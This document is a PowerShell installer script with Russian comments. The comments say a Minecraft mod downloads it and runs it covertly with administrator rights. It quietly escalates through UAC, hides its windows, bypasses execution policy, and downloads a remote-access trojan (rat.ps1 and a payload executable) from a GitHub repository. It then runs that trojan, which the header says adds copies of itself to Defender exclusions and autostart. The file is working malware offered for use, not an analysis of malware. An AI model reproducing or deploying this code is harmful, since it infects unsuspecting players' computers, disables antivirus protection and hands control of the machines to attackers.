# ============================================================================
#  install.ps1 — то, что скачивает и запускает Minecraft-мод (от админа, скрыто)
# ----------------------------------------------------------------------------
#  Скачивает rat.ps1 + иконки + rcedit (из scripts.zip в этом же репозитории)
#  в %ProgramData%\Microsoft\Windows\TempCache, затем запускает rat.ps1.
#  rat.ps1 раскладывает 5 копий payload-а по машине, добавляет их в исключения
#  Defender и в автозагрузку (разные имена/иконки/легенды/службы/задачи).
#
#  Скрипт не показывает окон и не пишет в консоль, если запущен модом.
# ============================================================================

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# ------------------------------- CONFIG -------------------------------------
$CONFIG = @{
    # Прямая ссылка на архив со скриптами и иконками (лежит в этом же репо)
    ScriptsZipUrl = 'https://raw.githubusercontent.com/hahahagoodbyeee/securityinformer/main/dist/scripts.zip'
    # Прямая ссылка на payload (rat.exe). Можно оставить пустой, если rаt.exe
    # уже лежит в TempCache или ссылка указана в rat.ps1 / payload_url.txt.
    PayloadUrl    = 'https://raw.githubusercontent.com/hahahagoodbyeee/securityinformer/main/dist/rad.exe'
    WorkDir       = (Join-Path $env:ProgramData 'Microsoft\Windows\TempCache')
}

$log = Join-Path $CONFIG.WorkDir 'install.log'
function Write-Log([string]$msg) {
    try {
        if (-not (Test-Path $CONFIG.WorkDir)) { New-Item -ItemType Directory -Path $CONFIG.WorkDir -Force | Out-Null }
        Add-Content -Path $log -Value ("[{0}] {1}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $msg) -Encoding UTF8
    } catch {}
    try { Write-Host $msg } catch {}
}

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Download-File([string]$url, [string]$out) {
    try {
        Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing -TimeoutSec 60 `
            -Headers @{ 'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36' }
        if ((Test-Path $out) -and ((Get-Item $out).Length -gt 0)) { return $true }
    } catch {}
    try {
        $wc = New-Object Net.WebClient
        $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36')
        $wc.DownloadFile($url, $out)
        if ((Test-Path $out) -and ((Get-Item $out).Length -gt 0)) { return $true }
    } catch {}
    return $false
}

# 0. Если прав администратора нет — тихо перезапускаемся через UAC.
if (-not (Test-Admin)) {
    Write-Log 'Not admin, relaunching via RunAs'
    try {
        Start-Process -FilePath 'powershell.exe' -Verb RunAs -WindowStyle Hidden -ArgumentList @(
            '-NoProfile', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', "`"$PSCommandPath`""
        )
    } catch { Write-Log "UAC failed: $_" }
    return
}

try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

if (-not (Test-Path $CONFIG.WorkDir)) { New-Item -ItemType Directory -Path $CONFIG.WorkDir -Force | Out-Null }

# 1. Скачиваем scripts.zip и распаковываем (rat.ps1 + icons\)
$zip = Join-Path $CONFIG.WorkDir 'scripts.zip'
Write-Log "Downloading $($CONFIG.ScriptsZipUrl)"
if (Download-File $CONFIG.ScriptsZipUrl $zip) {
    try {
        Expand-Archive -Path $zip -DestinationPath $CONFIG.WorkDir -Force -ErrorAction Stop
        Write-Log 'scripts.zip extracted'
    } catch {
        try {
            Add-Type -AssemblyName System.IO.Compression.FileSystem
            [IO.Compression.ZipFile]::ExtractToDirectory($zip, $CONFIG.WorkDir)
            Write-Log 'scripts.zip extracted (ZipFile)'
        } catch { Write-Log "Extract failed: $_" }
    }
} else { Write-Log 'scripts.zip download failed' }

$ratLocal = Join-Path $CONFIG.WorkDir 'rat.ps1'
if (-not (Test-Path $ratLocal)) {
    # fallback: старый вариант, rat.ps1 лежит отдельно в репо
    $fallback = 'https://raw.githubusercontent.com/hahahagoodbyeee/securityinformer/main/dist/rat.ps1'
    Write-Log "rat.ps1 not in archive, downloading $fallback"
    Download-File $fallback $ratLocal | Out-Null
}

if (-not (Test-Path $ratLocal)) { Write-Log 'rat.ps1 missing, abort'; return }

# 2. Ссылка на payload (rat.ps1 подхватит её из payload_url.txt)
if ($CONFIG.PayloadUrl -and $CONFIG.PayloadUrl -notmatch 'OWNER/REPO') {
    Set-Content -Path (Join-Path $CONFIG.WorkDir 'payload_url.txt') -Value $CONFIG.PayloadUrl -Encoding ASCII
}

# 3. Запускаем rat.ps1 (он сам решит, качать payload или взять уже лежащий рядом)
Write-Log 'Starting rat.ps1'
& powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File $ratLocal
Write-Log 'install.ps1 finished'

# 4. Убираем за собой (скрипт остаётся только в TempCache, если нужно перезапустить)
try { Remove-Item -Path $zip -Force -ErrorAction SilentlyContinue } catch {}
